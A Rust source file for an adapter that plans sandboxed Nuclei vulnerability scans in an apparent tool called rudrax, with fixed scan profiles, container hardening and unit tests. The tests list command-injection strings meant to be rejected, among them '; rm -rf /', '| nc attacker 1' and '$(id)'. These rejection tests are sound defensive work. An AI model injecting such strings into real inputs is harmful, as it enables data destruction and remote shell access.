//! Nuclei adapter.
//!
//! Nuclei is an *active* scanner, so a run requires an authorization record
//! whose methods include `active_scan`, a target inside project scope, and an
//! explicit operator confirmation. The adapter builds argv from typed values
//! only; the profile selects from a fixed template allowlist.

use std::collections::BTreeMap;

use crate::config::Config;
use crate::error::{AppError, AppResult};
use crate::tools::exec::{container_name_for, hardening_flags, probe};
use crate::tools::{Capability, HealthState, RunPlan, RunPlanRequest, ToolAdapter, ToolHealth};

pub struct NucleiAdapter;

/// Fixed template selections. A profile never reaches argv verbatim: it maps to
/// a known `-tags`/`-severity` pair here.
const PROFILES: &[(&str, &[&str], &str)] = &[
    (
        "safe-passive",
        &["-tags", "tech,detect,misconfig", "-severity", "info,low", "-rate-limit", "20"],
        "Technology and misconfiguration detection only, rate limited.",
    ),
    (
        "cves-high",
        &["-tags", "cve", "-severity", "high,critical", "-rate-limit", "20"],
        "Known-CVE templates at high and critical severity.",
    ),
    (
        "exposures",
        &["-tags", "exposure,file,backup", "-severity", "medium,high,critical", "-rate-limit", "20"],
        "Exposed files, backups and secrets.",
    ),
    (
        "api-misconfig",
        &["-tags", "api,misconfig,auth", "-severity", "medium,high,critical", "-rate-limit", "15"],
        "API-focused misconfiguration and authentication templates.",
    ),
];

pub fn profiles() -> Vec<(&'static str, &'static str)> {
    PROFILES.iter().map(|(id, _, desc)| (*id, *desc)).collect()
}

impl ToolAdapter for NucleiAdapter {
    fn id(&self) -> &'static str {
        "nuclei"
    }
    fn name(&self) -> &'static str {
        "Nuclei"
    }
    fn ui_provider(&self) -> &'static str {
        "rudrax"
    }
    fn capabilities(&self) -> Vec<Capability> {
        vec![
            Capability::VersionDetection,
            Capability::HealthCheck,
            Capability::RestrictedRun,
            Capability::ReportIngestion,
        ]
    }

    async fn health(&self, cfg: &Config) -> ToolHealth {
        let image = &cfg.tools.nuclei_image;
        let present = probe(
            &cfg.tools.docker_bin,
            &["image", "inspect", image, "--format", "{{.Id}}"],
            10,
        )
        .await
        .filter(|s| s.starts_with("sha256:"));

        let version = if present.is_some() {
            probe(
                &cfg.tools.docker_bin,
                &["run", "--rm", "--network", "none", image, "-version"],
                45,
            )
            .await
            .and_then(|out| {
                out.lines()
                    .find(|l| l.contains("Nuclei Engine Version"))
                    .and_then(|l| l.split(':').nth(1))
                    .map(|v| v.trim().to_string())
            })
        } else {
            None
        };

        ToolHealth {
            id: "nuclei",
            name: "Nuclei",
            ui_provider: "rudrax",
            installed: present.is_some(),
            version: version.clone(),
            state: match (present.is_some(), version.is_some()) {
                (true, true) => HealthState::Healthy,
                (true, false) => HealthState::Degraded,
                _ => HealthState::Stopped,
            },
            detail: if present.is_some() {
                format!("image {image} available")
            } else {
                format!("image {image} is not present locally")
            },
            endpoint: None,
            capabilities: self.capabilities(),
            checked_at: crate::db::now(),
        }
    }

    fn validate(&self, cfg: &Config, req: &RunPlanRequest) -> AppResult<RunPlan> {
        let url = crate::scope::validate_managed_url(req.target)?;
        let (_, profile_args, desc) = PROFILES
            .iter()
            .find(|(id, _, _)| *id == req.profile)
            .ok_or_else(|| {
                AppError::BadRequest(format!(
                    "unknown Nuclei profile '{}'; choose one of: {}",
                    req.profile,
                    PROFILES.iter().map(|(i, _, _)| *i).collect::<Vec<_>>().join(", ")
                ))
            })?;

        let work = req
            .work_dir
            .to_str()
            .ok_or_else(|| AppError::Internal("run directory is not valid UTF-8".into()))?;

        // The nuclei image ships with no templates and the run uses
        // `-disable-update-check`, so templates must come from a host checkout
        // bind-mounted read-only. Without them nuclei exits with "no templates
        // provided for scan". Populate the directory once with:
        //   docker run --rm -v <dir>:/templates projectdiscovery/nuclei:latest \
        //     -update-templates -update-template-dir /templates
        let templates = &cfg.tools.nuclei_templates_dir;
        if !templates.join("TEMPLATES-STATS.json").exists()
            && !templates.join("http").is_dir()
        {
            return Err(AppError::BadRequest(format!(
                "Nuclei templates are not installed at {}. Populate them once with \
                 `docker run --rm -v {0}:/templates {} -update-templates \
                 -update-template-dir /templates`.",
                templates.display(),
                cfg.tools.nuclei_image,
            )));
        }
        let templates = templates
            .to_str()
            .ok_or_else(|| AppError::Internal("templates directory is not valid UTF-8".into()))?;

        let mut argv: Vec<String> = vec!["run".into()];
        argv.extend(hardening_flags(cfg));
        argv.extend([
            "--name".into(),
            container_name_for(req.run_id),
            "-v".into(),
            format!("{work}:/out"),
            // Templates are read-only: a scan never needs to write them, and a
            // malicious target can never reach them to tamper with later runs.
            "-v".into(),
            format!("{templates}:/templates:ro"),
            cfg.tools.nuclei_image.clone(),
        ]);
        argv.extend([
            "-target".into(),
            url.to_string(),
            "-jsonl".into(),
            "-output".into(),
            "/out/nuclei.jsonl".into(),
            // Scan the read-only templates mount. The profile narrows this with
            // its own -tags / -severity below; -t only tells nuclei where the
            // checkout is, since the image has none and updates are disabled.
            "-t".into(),
            "/templates".into(),
            "-no-interactsh".into(), // OAST is off unless the OAST workspace enables it
            "-disable-update-check".into(),
            "-silent".into(),
            "-timeout".into(),
            "10".into(),
            "-retries".into(),
            "1".into(),
            "-concurrency".into(),
            "10".into(),
        ]);
        argv.extend(profile_args.iter().map(|s| s.to_string()));

        // Nuclei's `-H` takes header:value on the command line, which would put
        // the secret in the process table. Instead the header is written to a
        // 0600 file inside the run directory and passed with `-H <file>`, which
        // Nuclei accepts ("cli, file" per its own help text).
        let env = BTreeMap::new();
        let mut files: Vec<(String, String)> = Vec::new();
        if let Some((name, value)) = &req.auth_header {
            let header_name = crate::tools::validate_token("auth header name", name, 64)?;
            files.push(("headers.txt".into(), format!("{header_name}: {value}\n")));
            argv.extend(["-H".into(), "/out/headers.txt".into()]);
        }

        Ok(RunPlan {
            tool: "nuclei",
            argv,
            env,
            files,
            report_file: Some("nuclei.jsonl".into()),
            timeout_secs: cfg.run_timeout_secs,
            method: "active_scan",
            description: format!("Nuclei {} against {} — {}", req.profile, url, desc),
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn plan_for(target: &str, profile: &str) -> AppResult<RunPlan> {
        let mut cfg = Config::from_env();
        // The adapter now refuses to plan a run unless a templates checkout is
        // present. Point it at a throwaway directory with the marker the check
        // looks for, so the test does not depend on the host's real checkout
        // (which lives under a 0700 dir the test user cannot read).
        let tmp = std::env::temp_dir().join(format!("rudrax-tpl-test-{}", std::process::id()));
        std::fs::create_dir_all(tmp.join("http")).unwrap();
        cfg.tools.nuclei_templates_dir = tmp;
        let dir = std::path::PathBuf::from("/var/lib/rudrax/runs/1");
        NucleiAdapter.validate(
            &cfg,
            &RunPlanRequest {
                run_id: 1,
                project_id: 1,
                target,
                profile,
                work_dir: &dir,
                spec_file: None,
                auth_header: None,
            },
        )
    }

    #[test]
    fn unknown_profile_is_rejected() {
        assert!(plan_for("https://example.com", "whatever").is_err());
        assert!(plan_for("https://example.com", "-tags all").is_err());
    }

    #[test]
    fn plan_pins_resources_and_disables_oast() {
        let p = plan_for("https://example.com", "safe-passive").unwrap();
        assert_eq!(p.method, "active_scan");
        assert!(p.argv.contains(&"-no-interactsh".to_string()));
        assert!(p.argv.windows(2).any(|w| w[0] == "--cap-drop" && w[1] == "ALL"));
        assert!(p.argv.contains(&"--rm".to_string()));
        assert_eq!(p.report_file.as_deref(), Some("nuclei.jsonl"));
    }

    #[test]
    fn non_http_target_is_rejected() {
        assert!(plan_for("file:///etc/passwd", "safe-passive").is_err());
        assert!(plan_for("not a url", "safe-passive").is_err());
    }

    #[test]
    fn shell_metacharacters_in_target_are_rejected_at_url_validation() {
        // Nothing reaches a shell (argv is passed directly to execve), but the
        // URL validator rejects these shapes before that even matters.
        for bad in [
            "https://example.com; rm -rf /",
            "https://example.com && id",
            "https://example.com | nc attacker 1",
            "https://example.com`id`",
            "https://example.com$(id)",
        ] {
            assert!(
                plan_for(bad, "safe-passive").is_err(),
                "expected rejection for {bad}"
            );
        }
    }

    #[test]
    fn legitimate_target_stays_one_argv_element() {
        let p = plan_for("https://api.example.com/v1/users?q=1", "safe-passive").unwrap();
        let idx = p.argv.iter().position(|a| a == "-target").unwrap();
        assert_eq!(p.argv[idx + 1], "https://api.example.com/v1/users?q=1");
        // The whole URL is exactly one element; no splitting on ? or &.
        assert_eq!(
            p.argv.iter().filter(|a| a.contains("api.example.com")).count(),
            1
        );
    }
}
